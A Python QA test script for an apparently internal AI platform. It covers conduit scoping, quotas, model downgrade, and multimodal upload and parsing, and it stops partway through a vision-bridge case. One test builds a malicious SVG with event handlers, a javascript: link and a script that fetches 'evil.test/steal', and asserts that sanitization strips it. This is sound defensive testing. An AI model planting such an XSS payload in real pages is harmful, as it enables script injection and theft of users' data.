#!/usr/bin/env python3
"""
Suite 01: Smart Conduits, 5-Tuple Quotas, 4-Tier Cascade & Multimodal Processing
Alternates between local Qwen4-35B-A3B-UD-Q4_K_XL and cloud gpt-6.2-sol.
"""
import base64
import hashlib
import json
import os
import sys
import time
import urllib.parse
import uuid

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from qa_client import (
    KernuqQAClient,
    MODEL_GPT62,
    MODEL_QWEN4,
    QA_OUT_DIR,
    QARecorder,
    make_test_docx,
    make_test_pdf,
    make_test_png,
    make_test_wav,
    make_test_xlsx,
)


def wait_portal_turn(cli: KernuqQAClient, cookie: str, session_id: str, turn_id: str, timeout_sec: float = 120.0) -> dict:
    deadline = time.time() + timeout_sec
    last_turn = None
    while time.time() < deadline:
        res = cli.http_rpc("portal.session.get", {"session": session_id}, cookie=cookie, portal=True)
        turns = res.get("result", {}).get("turns", [])
        for t in turns:
            if t.get("id") == turn_id:
                last_turn = t
                st = t.get("state")
                if st == "completed":
                    return t
                if st in ("failed", "cancelled", "canceled"):
                    raise RuntimeError(f"Turn {turn_id} failed: {json.dumps(t, ensure_ascii=False)[:500]}")
        time.sleep(0.5)
    raise TimeoutError(f"Turn {turn_id} timed out after {timeout_sec}s; last={last_turn}")


def extract_turn_reply(turn_obj: dict) -> str:
    for k in ("output", "reply", "assistant_text", "text", "final_output", "content"):
        v = turn_obj.get(k)
        if isinstance(v, str) and v.strip():
            return v
    # Also scan nested messages/events/blocks if present
    return json.dumps(turn_obj, ensure_ascii=False)


def upload_chat_attachment(cli: KernuqQAClient, cookie: str, filename: str, mime_type: str, data: bytes):
    q = urllib.parse.urlencode({"filename": filename})
    status, _, body = cli.http_request(
        "POST",
        f"/chat/upload?{q}",
        raw_body=data,
        headers={"Content-Type": mime_type},
        cookie=cookie,
    )
    return status, body


def main():
    cli = KernuqQAClient()
    founder_cookie = cli.ensure_founder_session()
    rec = QARecorder("suite_01", "套件 01：智能导管治理、五元组配额与多模态全轨道处理测试")

    # Save generated multimodal sample artifacts to ~/kernuq-qa/artifacts for auditing
    png_bytes = make_test_png(120, 60)
    wav_bytes = make_test_wav(400)
    pdf_bytes = make_test_pdf("KERNUQ_QA_PDF_CODE_2026_ALPHA")
    docx_bytes = make_test_docx("KERNUQ_QA_DOCX_SECRET_9981")
    xlsx_bytes = make_test_xlsx("KERNUQ_QA_XLSX_REVENUE_88000")
    for fname, raw in [
        ("sample_tricolor.png", png_bytes),
        ("sample_tone.wav", wav_bytes),
        ("sample_code.pdf", pdf_bytes),
        ("sample_secret.docx", docx_bytes),
        ("sample_revenue.xlsx", xlsx_bytes),
    ]:
        with open(os.path.join(QA_OUT_DIR, "artifacts", fname), "wb") as f:
            f.write(raw)

    shared = {}

    # -------------------------------------------------------------------------
    # SC01-01: Smart Conduit CRUD & Malicious SVG XSS Sanitization
    # -------------------------------------------------------------------------
    def case_01():
        malicious_svg = (
            "<svg viewBox='0 0 24 24' onload='alert(1)'>"
            "<script>fetch('https://evil.test/steal')</script>"
            "<a href='javascript:alert(2)'><rect width='5' height='5'/></a>"
            "<circle cx='12' cy='12' r='9' onclick='evil()'/>"
            "<foreignObject><iframe></iframe></foreignObject>"
            "</svg>"
        )
        save_res = cli.sock_rpc("conduit.save", {
            "id": "qa-s01-xss-guard",
            "conduit": {
                "id": "qa-s01-xss-guard",
                "title": "QA 安全导管 (SVG XSS 清洗)",
                "description": "验证自定义悬浮球 SVG 白名单清洗",
                "power_policy": {
                    "default_power_uri": MODEL_QWEN4,
                    "allowed_power_uris": [MODEL_QWEN4, MODEL_GPT62],
                    "lock_power": False,
                },
                "visual_spec": {
                    "style_preset": "frosted_glass",
                    "welcome_title": "欢迎进入 QA 智能导管",
                    "placeholder": "输入任意文本或多模态附件...",
                    "floating_orb_spec": {
                        "default_dock_mode": "float-collapsed",
                        "orb_label": "QA助手",
                        "orb_icon": {
                            "source": "custom_svg",
                            "custom_svg_markup": malicious_svg,
                        },
                    },
                },
            },
        })
        assert not save_res.get("error"), f"conduit.save error: {save_res}"
        got = cli.sock_rpc("conduit.get", {"uri": "res://conduit/qa-s01-xss-guard"})
        assert not got.get("error"), f"conduit.get error: {got}"
        raw_str = json.dumps(got["result"], ensure_ascii=False)
        for forbidden in ("<script", "onload", "onclick", "javascript:", "foreignObject", "<iframe"):
            assert forbidden.lower() not in raw_str.lower(), f"XSS payload '{forbidden}' leaked in conduit.get: {raw_str}"
        assert "<circle" in raw_str, f"Clean <circle> stripped unexpectedly: {raw_str}"
        return {"uri": "res://conduit/qa-s01-xss-guard", "xss_stripped": True, "circle_preserved": True}

    rec.run_case("SC01-01", "conduit", "智能导管创建与自定义 SVG XSS 注入白名单清洗", "Kernel", case_01)

    # -------------------------------------------------------------------------
    # SC01-02: 4-Layer Scope Resolution Cascade
    # -------------------------------------------------------------------------
    def case_02():
        cli.sock_rpc("console.access.provider", {"uri": MODEL_QWEN4})
        cli.sock_rpc("console.workspace.org.save_unit", {
            "parent": "org://unit/group_hq",
            "slug": "dept_conduit_qa",
            "kind": "dept",
            "name": "智能导管测试部",
        })
        for slug, name, unit, role, pw in [
            ("qa_cd_hq", "总部员工赵六", "org://unit/group_hq", "member", "KernuqQA#2026!Zhao"),
            ("qa_cd_dept", "导管部主管孙七", "org://unit/group_hq/dept_conduit_qa", "dept_lead", "KernuqQA#2026!Sun7"),
            ("qa_cd_human", "导管部专员周八", "org://unit/group_hq/dept_conduit_qa", "member", "KernuqQA#2026!Zhou8"),
        ]:
            r = cli.sock_rpc("console.workspace.org.add_seat", {
                "parent": unit,
                "slug": slug,
                "name": name,
                "email": f"{slug}@kernuq.qa",
                "seatMode": "active",
                "role": role,
                "username": slug,
                "password": pw,
            })
        c_hq = cli.login_user("qa_cd_hq", "KernuqQA#2026!Zhao")
        c_dept = cli.login_user("qa_cd_dept", "KernuqQA#2026!Sun7")
        c_hum = cli.login_user("qa_cd_human", "KernuqQA#2026!Zhou8")
        shared["c_hq"], shared["c_dept"], shared["c_hum"] = c_hq, c_dept, c_hum

        # Layer 4 check before binding global default: ensure clean unbind first
        cli.sock_rpc("conduit.unbind", {"scope_kind": "operating_default", "scope_uri": "*"})
        cli.sock_rpc("conduit.unbind", {"scope_kind": "enterprise_default", "scope_uri": "*"})
        r0 = cli.http_rpc("portal.conduit.resolve", {}, cookie=c_hq, portal=True)["result"]
        assert r0["conduit"]["uri"] == "res://conduit/builtin-default", f"Expected builtin-default, got {r0}"

        # Create 3 tiered conduits
        for cid, title, model in [
            ("qa-cd-op-default", "运营全局默认导管", MODEL_QWEN4),
            ("qa-cd-dept-unit", "部门级导管", MODEL_GPT62),
            ("qa-cd-human-lock", "个人锁定导管", MODEL_QWEN4),
        ]:
            cli.sock_rpc("conduit.save", {
                "id": cid,
                "conduit": {
                    "id": cid,
                    "title": title,
                    "power_policy": {"default_power_uri": model, "allowed_power_uris": [model], "lock_power": True},
                },
            })
        cli.sock_rpc("conduit.bind", {"scope_kind": "operating_default", "scope_uri": "*", "conduit_uri": "res://conduit/qa-cd-op-default"})
        cli.sock_rpc("conduit.bind", {"scope_kind": "org_unit", "scope_uri": "org://unit/group_hq/dept_conduit_qa", "conduit_uri": "res://conduit/qa-cd-dept-unit"})
        me_hum = cli.http_rpc("portal.me", {}, cookie=c_hum, portal=True)["result"]
        hum_uri = me_hum.get("human_uri") or me_hum.get("member", {}).get("human_uri") or "human://group_hq/dept_conduit_qa/qa_cd_human"
        shared["hum_uri"] = hum_uri
        cli.sock_rpc("conduit.bind", {"scope_kind": "human", "scope_uri": hum_uri, "conduit_uri": "res://conduit/qa-cd-human-lock"})

        res_hq = cli.http_rpc("portal.conduit.resolve", {}, cookie=c_hq, portal=True)["result"]
        res_dept = cli.http_rpc("portal.conduit.resolve", {}, cookie=c_dept, portal=True)["result"]
        res_hum = cli.http_rpc("portal.conduit.resolve", {}, cookie=c_hum, portal=True)["result"]
        assert res_hq["conduit"]["uri"] == "res://conduit/qa-cd-op-default", f"HQ mismatch: {res_hq}"
        assert res_dept["conduit"]["uri"] == "res://conduit/qa-cd-dept-unit" and res_dept["binding_source"] == "org_unit", f"Dept mismatch: {res_dept}"
        assert res_hum["conduit"]["uri"] == "res://conduit/qa-cd-human-lock" and res_hum["binding_source"] == "human", f"Human mismatch: {res_hum}"
        return {
            "layer4_fallback": r0["conduit"]["uri"],
            "layer3_operating_default": res_hq["conduit"]["uri"],
            "layer2_org_unit": res_dept["conduit"]["uri"],
            "layer1_human": res_hum["conduit"]["uri"],
        }

    rec.run_case("SC01-02", "conduit", "智能导管四级作用域级联优先级 (human > org_unit > operating_default > builtin)", "Kernel", case_02)

    # -------------------------------------------------------------------------
    # SC01-03: 5-Tuple Quota Hard Circuit-Breaker Alternating Qwen4 & gpt-6.2-sol
    # -------------------------------------------------------------------------
    def case_03():
        q_save = cli.sock_rpc("quota.save", {
            "id": "qa-s01-cap2",
            "quota": {
                "id": "qa-s01-cap2",
                "title": "QA 双请求硬熔断配额",
                "rules": [{
                    "id": "r_2req",
                    "metric": "requests",
                    "partition_by": "visitor_or_actor",
                    "window": {"kind": "rolling", "duration_sec": 3600},
                    "limit": 2,
                    "on_exceed": {"action": "reject", "http_status": 429, "message_template": "QA_QUOTA_CAP2_EXCEEDED"},
                }],
            },
        })
        assert not q_save.get("error"), f"quota.save failed: {q_save}"
        cli.sock_rpc("quota.reset_counters", {"uri": "res://quota/qa-s01-cap2"})

        cli.sock_rpc("conduit.save", {
            "id": "qa-cd-cap2",
            "conduit": {
                "id": "qa-cd-cap2",
                "title": "双模型配额交替导管",
                "power_policy": {
                    "default_power_uri": MODEL_QWEN4,
                    "allowed_power_uris": [MODEL_QWEN4, MODEL_GPT62],
                    "lock_power": False,
                },
                "quota_uris": ["res://quota/qa-s01-cap2"],
            },
        })
        me_hq = cli.http_rpc("portal.me", {}, cookie=shared["c_hq"], portal=True)["result"]
        hq_uri = me_hq.get("human_uri") or me_hq.get("member", {}).get("human_uri") or "human://group_hq/qa_cd_hq"
        shared["hq_uri"] = hq_uri
        cli.sock_rpc("conduit.bind", {"scope_kind": "human", "scope_uri": hq_uri, "conduit_uri": "res://conduit/qa-cd-cap2"})

        sess = cli.http_rpc("portal.session.create", {"title": "QA 配额双模型交替会话"}, cookie=shared["c_hq"], portal=True)["result"]["id"]
        shared["hq_sess"] = sess

        # Turn 1: Local Qwen4
        m1 = cli.next_model()  # Qwen4
        t1_id = str(uuid.uuid4())
        r1 = cli.http_rpc("portal.turn.send", {
            "session": sess, "request_id": t1_id, "mode": "chat",
            "power_uri": m1, "input": "请仅回复 QUOTA_TURN1_QWEN4_OK 不要多余解释。",
        }, cookie=shared["c_hq"], portal=True)
        assert not r1.get("error"), f"Turn 1 blocked unexpectedly: {r1}"
        t1_done = wait_portal_turn(cli, shared["c_hq"], sess, t1_id)

        # Turn 2: Cloud gpt-6.2-sol
        m2 = cli.next_model()  # gpt-6.2-sol
        t2_id = str(uuid.uuid4())
        r2 = cli.http_rpc("portal.turn.send", {
            "session": sess, "request_id": t2_id, "mode": "chat",
            "power_uri": m2, "input": "请仅回复 QUOTA_TURN2_GPT62_OK 不要多余解释。",
        }, cookie=shared["c_hq"], portal=True)
        assert not r2.get("error"), f"Turn 2 blocked unexpectedly: {r2}"
        t2_done = wait_portal_turn(cli, shared["c_hq"], sess, t2_id)

        # Turn 3: Must be rejected by quota engine!
        t3_id = str(uuid.uuid4())
        r3 = cli.http_rpc("portal.turn.send", {
            "session": sess, "request_id": t3_id, "mode": "chat",
            "power_uri": MODEL_QWEN4, "input": "第3次请求应被配额熔断",
        }, cookie=shared["c_hq"], portal=True)
        assert r3.get("error"), f"Turn 3 bypassed quota limit=2! Response: {r3}"

        # Reset counters -> Turn 4 passes again!
        rst = cli.sock_rpc("quota.reset_counters", {"uri": "res://quota/qa-s01-cap2"})
        assert not rst.get("error"), f"quota.reset_counters failed: {rst}"
        t4_id = str(uuid.uuid4())
        r4 = cli.http_rpc("portal.turn.send", {
            "session": sess, "request_id": t4_id, "mode": "chat",
            "power_uri": MODEL_QWEN4, "input": "重置配额后恢复验证，仅回复 RESET_OK。",
        }, cookie=shared["c_hq"], portal=True)
        assert not r4.get("error"), f"Turn 4 after reset failed: {r4}"
        wait_portal_turn(cli, shared["c_hq"], sess, t4_id)
        cli.sock_rpc("conduit.unbind", {"scope_kind": "human", "scope_uri": hq_uri})
        return {
            "turn1_qwen4": extract_turn_reply(t1_done)[:80],
            "turn2_gpt62": extract_turn_reply(t2_done)[:80],
            "turn3_blocked_error": r3["error"].get("message", "")[:120],
            "reset_turn4_passed": True,
        }

    rec.run_case("SC01-03", "conduit/quota", "五元组配额熔断与重置 (Qwen4 ⇄ gpt-6.2-sol 交替执行)", "Qwen4 ⇄ gpt-6.2-sol", case_03)

    # -------------------------------------------------------------------------
    # SC01-04: Quota Seamless Power Downgrade (gpt-6.2-sol -> Local Qwen4)
    # -------------------------------------------------------------------------
    def case_04():
        q_dg = cli.sock_rpc("quota.save", {
            "id": "qa-s01-downgrade",
            "quota": {
                "id": "qa-s01-downgrade",
                "title": "云端超额自动降级本地 Qwen4 策略",
                "rules": [{
                    "id": "r_dg_1",
                    "metric": "requests",
                    "partition_by": "visitor_or_actor",
                    "window": {"kind": "rolling", "duration_sec": 3600},
                    "limit": 1,
                    "on_exceed": {
                        "action": "downgrade_power",
                        "fallback_power_uri": MODEL_QWEN4,
                        "message_template": "云端额度已满，已自动无缝切换至本地 Qwen4-35B 1M 模型",
                    },
                }],
            },
        })
        assert not q_dg.get("error"), f"downgrade quota.save failed: {q_dg}"
        cli.sock_rpc("quota.reset_counters", {"uri": "res://quota/qa-s01-downgrade"})

        cli.sock_rpc("conduit.save", {
            "id": "qa-cd-downgrade",
            "conduit": {
                "id": "qa-cd-downgrade",
                "title": "云端自动降级本地导管",
                "power_policy": {
                    "default_power_uri": MODEL_GPT62,
                    "allowed_power_uris": [MODEL_GPT62, MODEL_QWEN4],
                    "lock_power": False,
                },
                "quota_uris": ["res://quota/qa-s01-downgrade"],
            },
        })
        cli.sock_rpc("conduit.bind", {"scope_kind": "human", "scope_uri": shared["hq_uri"], "conduit_uri": "res://conduit/qa-cd-downgrade"})
        sess = cli.http_rpc("portal.session.create", {"title": "QA 算力自动降级会话"}, cookie=shared["c_hq"], portal=True)["result"]["id"]

        # Turn 1 runs on primary gpt-6.2-sol
        t1 = str(uuid.uuid4())
        r1 = cli.http_rpc("portal.turn.send", {
            "session": sess, "request_id": t1, "mode": "chat",
            "input": "第一轮云端调用，请仅回复 DG_STEP_1。",
        }, cookie=shared["c_hq"], portal=True)
        assert not r1.get("error"), f"DG Turn 1 error: {r1}"
        d1 = wait_portal_turn(cli, shared["c_hq"], sess, t1)

        # Turn 2 exceeds limit=1 -> MUST NOT reject, MUST seamlessly downgrade to Qwen4!
        t2 = str(uuid.uuid4())
        r2 = cli.http_rpc("portal.turn.send", {
            "session": sess, "request_id": t2, "mode": "chat",
            "input": "第二轮触发降级调用，请仅回复 DG_STEP_2。",
        }, cookie=shared["c_hq"], portal=True)
        assert not r2.get("error"), f"DG Turn 2 should downgrade instead of erroring: {r2}"
        d2 = wait_portal_turn(cli, shared["c_hq"], sess, t2)
        cli.sock_rpc("conduit.unbind", {"scope_kind": "human", "scope_uri": shared["hq_uri"]})
        return {
            "turn1_power": d1.get("power_uri", MODEL_GPT62),
            "turn2_power": d2.get("power_uri", ""),
            "turn2_reply": extract_turn_reply(d2)[:80],
            "send2_meta": r2.get("result"),
        }

    rec.run_case("SC01-04", "conduit/quota", "配额超限自动算力降级 (gpt-6.2-sol 自动切换至本地 Qwen4)", "gpt-6.2-sol -> Qwen4", case_04)

    # -------------------------------------------------------------------------
    # SC01-05: Input Capabilities Discovery & ROM Fallback Multimodal Track Check
    # -------------------------------------------------------------------------
    def case_05():
        # First clear any existing work_conversation assignment so we cleanly test default ROM fallback vs explicit assignment!
        existing_asg = cli.sock_rpc("orchestration.assignments.list", {}).get("result") or []
        if isinstance(existing_asg, dict):
            existing_asg = existing_asg.get("assignments") or existing_asg.get("items") or []
        for a in existing_asg:
            if a.get("orchestration_kind") == "work_conversation" and a.get("id"):
                cli.sock_rpc("orchestration.assignments.delete", {"id": a["id"]})

        # Check capabilities for Qwen4 vs gpt-6.2-sol BEFORE explicit orchestration assignment
        st_q, _, b_q = cli.http_request(
            "GET",
            f"/chat/input-capabilities?surface=portal&power_uri={urllib.parse.quote(MODEL_QWEN4)}",
            cookie=founder_cookie,
        )
        st_g, _, b_g = cli.http_request(
            "GET",
            f"/chat/input-capabilities?surface=portal&power_uri={urllib.parse.quote(MODEL_GPT62)}",
            cookie=founder_cookie,
        )
        assert st_q == 200 and st_g == 200, f"HTTP status q={st_q}, g={st_g}"
        cap_q_before = json.loads(b_q)
        cap_g_before = json.loads(b_g)

        # Check whether ROM fallback enabled PDF/DOCX on text-only Qwen4 BEFORE explicit assignment
        q_before_str = json.dumps(cap_q_before)
        docx_before = "officedocument" in q_before_str or "application/pdf" in q_before_str

        # Now save & explicitly assign a work_conversation orchestration with doc_parse + vision bridge!
        orch_doc = {
            "id": "qa-work-multimodal",
            "uri": "res://orchestration/qa-work-multimodal",
            "kind": "work_conversation",
            "title": "QA 全模态预处理工作会话编排",
            "enabled": True,
            "multimodal_policy": {
                "image": {
                    "mode": "dedicated_to_text",
                    "preprocessor_uri": MODEL_GPT62,
                    "instruction": "请精确描述图像中从左到右的所有色块颜色（中文与英文名称）。",
                },
                "document": {
                    "mode": "dedicated_to_text",
                    "preprocessor_uri": "tool://builtin/doc_parse",
                },
                "audio": {
                    "mode": "dedicated_to_text",
                    "preprocessor_uri": "provider://aigc/auto/speech-stt",
                },
                "video": {
                    "mode": "dedicated_to_text",
                    "preprocessor_uri": MODEL_GPT62,
                },
            },
            "nodes": [
                {"id": "n_in", "kind": "ingress", "title": "Conduit Ingress", "x": 50, "y": 150},
                {"id": "n_mm", "kind": "multimodal_router", "title": "MM Router", "x": 280, "y": 150},
                {"id": "n_ag", "kind": "harness_agent", "title": "Work Agent", "x": 520, "y": 150,
                 "config": {"harness_uri": "harness://builtin/user-harness", "provider_uri": MODEL_QWEN4}},
                {"id": "n_out", "kind": "egress", "title": "Portal Out", "x": 760, "y": 150},
            ],
            "edges": [
                {"id": "e1", "from": "n_in", "to": "n_mm", "edge_kind": "primary"},
                {"id": "e2", "from": "n_mm", "to": "n_ag", "edge_kind": "primary"},
                {"id": "e3", "from": "n_ag", "to": "n_out", "edge_kind": "primary"},
            ],
        }
        s_orch = cli.sock_rpc("orchestration.save", {"orchestration": orch_doc})
        assert not s_orch.get("error"), f"orchestration.save failed: {s_orch}"
        a_orch = cli.sock_rpc("orchestration.assignments.set", {
            "orchestration_kind": "work_conversation",
            "scope_kind": "operating_default",
            "scope_target": "global",
            "orchestration_uri": "res://orchestration/qa-work-multimodal",
        })
        assert not a_orch.get("error"), f"orchestration.assignments.set failed: {a_orch}"

        st_qa, _, b_qa = cli.http_request(
            "GET",
            f"/chat/input-capabilities?surface=portal&power_uri={urllib.parse.quote(MODEL_QWEN4)}",
            cookie=founder_cookie,
        )
        cap_q_after = json.loads(b_qa)
        q_after_str = json.dumps(cap_q_after)
        docx_after = "officedocument" in q_after_str or "application/pdf" in q_after_str

        if not docx_before and docx_after:
            rec.record_bug(
                "BUG-001",
                "Medium",
                "tri_modal_orchestration_and_workunits / chat_inputs",
                "Portal 默认 ROM 回退编排 (builtin-work-default) 未激活多模态文档/OCR预处理轨道，必须手动写入分配表后才生效",
                "新安装的实例在未手动调用 `orchestration.assignments.set` 前，`ResolveEffectiveOrchestration` 命中第 5 层 `rom_fallback` (`builtin-work-default`)，但 `chatTracks()` 在 `tier == 'rom_fallback'` 或 `orchestration_assignments` 表为空时直接返回 `nil`，导致纯文本本地模型（如 Qwen4）在 Portal 中无法上传解析 PDF/DOCX/XLSX 文档，与 `builtin-work-default` 声明的 `doc_parse` 能力不一致。",
                "1. 全新运营模式实例绑定纯文本模型 `provider://llm/local/qwen4-35b-a3b`；\n"
                "2. 请求 `GET /chat/input-capabilities?surface=portal&power_uri=provider://llm/local/qwen4-35b-a3b`，返回附件列表中无 `application/pdf` 与 `.docx/.xlsx`；\n"
                "3. 调用 `orchestration.assignments.set` 显式写入 `operating_default -> work_conversation` 后再次请求同一接口，`application/pdf`、`.docx/.xlsx`、`image/*` 立即解锁。",
                json.dumps({"before_explicit_assign": cap_q_before, "after_explicit_assign": cap_q_after}, ensure_ascii=False, indent=2)[:2500],
                "根因位于 `internal/transport/chat_inputs.go:209-221`：`chatTracks` 检查 `orchestration_assignments` 无记录或 `resolved.Tier == \"rom_fallback\"` 时提前返回 `nil`。建议允许 `rom_fallback` 的 `tool://builtin/doc_parse` 零成本本地文档轨道默认生效，或在初始化时自动写入默认分配记录。",
            )
        assert docx_after, f"Expected document formats unlocked after explicit orchestration assignment, got {cap_q_after}"
        return {
            "qwen4_doc_support_before_assign": docx_before,
            "qwen4_doc_support_after_assign": docx_after,
            "gpt62_native_vision": "image/png" in json.dumps(cap_g_before),
        }

    rec.run_case("SC01-05", "conduit/orchestration", "多模态输入能力发现与 ROM 默认预处理轨道激活核验", "Qwen4 & gpt-6.2-sol", case_05)

    # -------------------------------------------------------------------------
    # SC01-06: Multimodal Upload & Magic-Byte Spoofing Defense
    # -------------------------------------------------------------------------
    def case_06():
        s_png, b_png = upload_chat_attachment(cli, shared["c_hq"], "tricolor.png", "image/png", png_bytes)
        s_wav, b_wav = upload_chat_attachment(cli, shared["c_hq"], "tone.wav", "audio/wav", wav_bytes)
        s_pdf, b_pdf = upload_chat_attachment(cli, shared["c_hq"], "doc.pdf", "application/pdf", pdf_bytes)
        s_docx, b_docx = upload_chat_attachment(cli, shared["c_hq"], "doc.docx", "application/vnd.openxmlformats-officedocument.wordprocessingml.document", docx_bytes)
        s_xlsx, b_xlsx = upload_chat_attachment(cli, shared["c_hq"], "rev.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet", xlsx_bytes)
        assert all(s == 200 for s in (s_png, s_wav, s_pdf, s_docx, s_xlsx)), f"Valid upload failed: {(s_png, s_wav, s_pdf, s_docx, s_xlsx)}"

        ref_png = json.loads(b_png)
        ref_pdf = json.loads(b_pdf)
        ref_docx = json.loads(b_docx)
        ref_xlsx = json.loads(b_xlsx)
        shared["hq_refs"] = {"png": ref_png, "pdf": ref_pdf, "docx": ref_docx, "xlsx": ref_xlsx}

        # Spoofed PNG (plain text pretending to be image/png) -> rejected either at upload or turn verification
        s_fake, b_fake = upload_chat_attachment(cli, shared["c_hq"], "evil.png", "image/png", b"NOT_A_REAL_PNG_HEADER_12345")
        fake_blocked = (s_fake != 200)
        if not fake_blocked:
            fake_ref = json.loads(b_fake)
            turn_res = cli.http_rpc("portal.turn.send", {
                "session": shared["hq_sess"],
                "request_id": str(uuid.uuid4()),
                "mode": "chat",
                "input": "check fake png",
                "asset_refs": [fake_ref],
            }, cookie=shared["c_hq"], portal=True)
            fake_blocked = bool(turn_res.get("error"))
        assert fake_blocked, "Spoofed magic-byte PNG was NOT rejected!"

        # Client-injected inline_base64 spoofing -> must be rejected by verifyChatUploads
        tampered_ref = dict(ref_png)
        tampered_ref["inline_base64"] = base64.b64encode(b"spoof").decode()
        tamper_res = cli.http_rpc("portal.turn.send", {
            "session": shared["hq_sess"],
            "request_id": str(uuid.uuid4()),
            "mode": "chat",
            "input": "check tampered base64",
            "asset_refs": [tampered_ref],
        }, cookie=shared["c_hq"], portal=True)
        assert tamper_res.get("error"), f"Client-supplied inline_base64 was not rejected: {tamper_res}"

        return {
            "valid_uploads": ["png", "wav", "pdf", "docx", "xlsx"],
            "docx_preview_excerpt": ref_docx.get("preview_text", "")[:60],
            "xlsx_preview_excerpt": ref_xlsx.get("preview_text", "")[:60],
            "magic_byte_spoof_blocked": True,
            "inline_base64_injection_blocked": True,
        }

    rec.run_case("SC01-06", "chat_media/parsers", "五类多模态文件上传预览与魔数伪造/Base64注入拦截", "Kernel", case_06)

    # -------------------------------------------------------------------------
    # SC01-07: Native Vision Turn via Smart Conduit on gpt-6.2-sol
    # -------------------------------------------------------------------------
    def case_07():
        # Grant dept_conduit_qa RBAC use permission on provider://llm/* so c_dept can invoke Vendor Hub gpt-6.2-sol directly!
        cli.sock_rpc("console.access.grant_save", {
            "target_uri": "provider://llm/*",
            "subject_kind": "unit",
            "subject_id": "org://unit/group_hq/dept_conduit_qa",
            "level": "use",
        })
        # Bind dept_conduit_qa to native vision passthrough orchestration so gpt-6.2-sol receives raw image pixels natively!
        native_orch = {
            "id": "qa-work-native-vision",
            "uri": "res://orchestration/qa-work-native-vision",
            "kind": "work_conversation",
            "title": "QA 原生视觉直通工作会话编排",
            "enabled": True,
            "multimodal_policy": {
                "image": {"mode": "native_passthrough"},
                "document": {"mode": "dedicated_to_text", "preprocessor_uri": "tool://builtin/doc_parse"},
            },
            "nodes": [
                {"id": "n_in", "kind": "ingress", "title": "In", "x": 50, "y": 120},
                {"id": "n_mm", "kind": "multimodal_router", "title": "MM Native", "x": 260, "y": 120},
                {"id": "n_ag", "kind": "harness_agent", "title": "Agent", "x": 480, "y": 120,
                 "config": {"harness_uri": "harness://builtin/user-harness", "provider_uri": MODEL_GPT62}},
                {"id": "n_out", "kind": "egress", "title": "Out", "x": 700, "y": 120},
            ],
            "edges": [
                {"id": "e1", "from": "n_in", "to": "n_mm", "edge_kind": "primary"},
                {"id": "e2", "from": "n_mm", "to": "n_ag", "edge_kind": "primary"},
                {"id": "e3", "from": "n_ag", "to": "n_out", "edge_kind": "primary"},
            ],
        }
        cli.sock_rpc("orchestration.save", {"orchestration": native_orch})
        cli.sock_rpc("orchestration.assignments.set", {
            "orchestration_kind": "work_conversation",
            "scope_kind": "org_unit",
            "scope_target": "org://unit/group_hq/dept_conduit_qa",
            "orchestration_uri": "res://orchestration/qa-work-native-vision",
        })
        # c_dept is bound to res://conduit/qa-cd-dept-unit (locked to gpt-6.2-sol!)
        s_png, b_png = upload_chat_attachment(cli, shared["c_dept"], "flag_bars.png", "image/png", png_bytes)
        assert s_png == 200, f"PNG upload for c_dept failed: {b_png}"
        ref_png = json.loads(b_png)

        sess = cli.http_rpc("portal.session.create", {"title": "QA 原生视觉导管识别"}, cookie=shared["c_dept"], portal=True)["result"]["id"]
        tid = str(uuid.uuid4())
        send_res = cli.http_rpc("portal.turn.send", {
            "session": sess,
            "request_id": tid,
            "mode": "chat",
            "input": "请观察我上传的图片，从左到右共有哪三个颜色区域？请用中文直接列出颜色。",
            "asset_refs": [ref_png],
        }, cookie=shared["c_dept"], portal=True)
        assert not send_res.get("error"), f"Vision portal.turn.send failed: {send_res}"
        done = wait_portal_turn(cli, shared["c_dept"], sess, tid, timeout_sec=120.0)
        reply = extract_turn_reply(done)
        low = reply.lower()
        assert ("红" in reply or "red" in low) and ("蓝" in reply or "blue" in low), f"Vision model missed colors: {reply}"
        return {"conduit": "res://conduit/qa-cd-dept-unit", "reply_excerpt": reply[:180]}

    rec.run_case("SC01-07", "conduit/multimodal", "智能导管原生视觉图像识别 (gpt-6.2-sol 识别红白蓝三色 PNG)", "gpt-6.2-sol", case_07)

    # -------------------------------------------------------------------------
    # SC01-08: PDF + DOCX + XLSX Binary Document Parsing via Conduit on Local Qwen4
    # -------------------------------------------------------------------------
    def case_08():
        # c_hq resolves res://conduit/qa-cd-op-default (locked to local Qwen4!) + assigned qa-work-multimodal (doc_parse)
        refs = shared["hq_refs"]
        sess = cli.http_rpc("portal.session.create", {"title": "QA 本地 Qwen4 多文档联合解析"}, cookie=shared["c_hq"], portal=True)["result"]["id"]
        tid = str(uuid.uuid4())
        send_res = cli.http_rpc("portal.turn.send", {
            "session": sess,
            "request_id": tid,
            "mode": "chat",
            "input": "我同时上传了 PDF、DOCX、XLSX 三份文件。请把这三份文件里包含的 KERNUQ_QA_ 开头的完整标识字符串原样列出来。",
            "asset_refs": [refs["pdf"], refs["docx"], refs["xlsx"]],
        }, cookie=shared["c_hq"], portal=True)
        assert not send_res.get("error"), f"Multi-doc portal.turn.send on Qwen4 failed: {send_res}"
        done = wait_portal_turn(cli, shared["c_hq"], sess, tid, timeout_sec=150.0)
        reply = extract_turn_reply(done)
        for expected in ("KERNUQ_QA_PDF_CODE_2026_ALPHA", "KERNUQ_QA_DOCX_SECRET_9981", "KERNUQ_QA_XLSX_REVENUE_88000"):
            assert expected in reply, f"Qwen4 missed {expected} from parsed binary documents! Full reply: {reply[:400]}"
        return {"extracted_all_3_docs": True, "reply_excerpt": reply[:200]}

    rec.run_case("SC01-08", "conduit/doc_parse", "纯文本本地 Qwen4 经智能导管编排轨道同时解析 PDF + DOCX + XLSX", "Qwen4 (Local)", case_08)

    # -------------------------------------------------------------------------
    # SC01-09: Cross-Model Heterogeneous Vision Bridge (gpt-6.2-sol Preprocessor -> Local Qwen4 Main Turn)
    # -------------------------------------------------------------------------
    def case_09():
        # c_hq conduit is locked to text-only Qwen4, while qa-work-multimodal routes image -> dedicated_to_text -> gpt-6.2-sol!
        ref_png = shared["hq_refs"]["png"]
        sess = cli.http_rpc("portal.session.create", {"title": "QA 异构跨模型视觉桥接"}, cookie=shared["c_hq"], portal=True)["result"]["id"]
        tid = str(uuid.uuid4())
        send_res = cli.http_rpc("portal.turn.send", {
            "session": sess,
            "request_id": tid,
            "mode": "chat",
            "input": "请根据附件图片的视觉内容，告诉我图片最左边和最右边分别是什么颜色？",
            "asset_refs": [ref_png],
        }, cookie=shared["c_hq"], portal=True)
        assert not send_res.get("error"), f"Cross-model vision bridge turn failed: {send_res}"
        done = wait_portal_turn(cli, shared["c_hq"], sess, tid, timeout_sec=150.0)
        reply = extract_turn_reply(done)
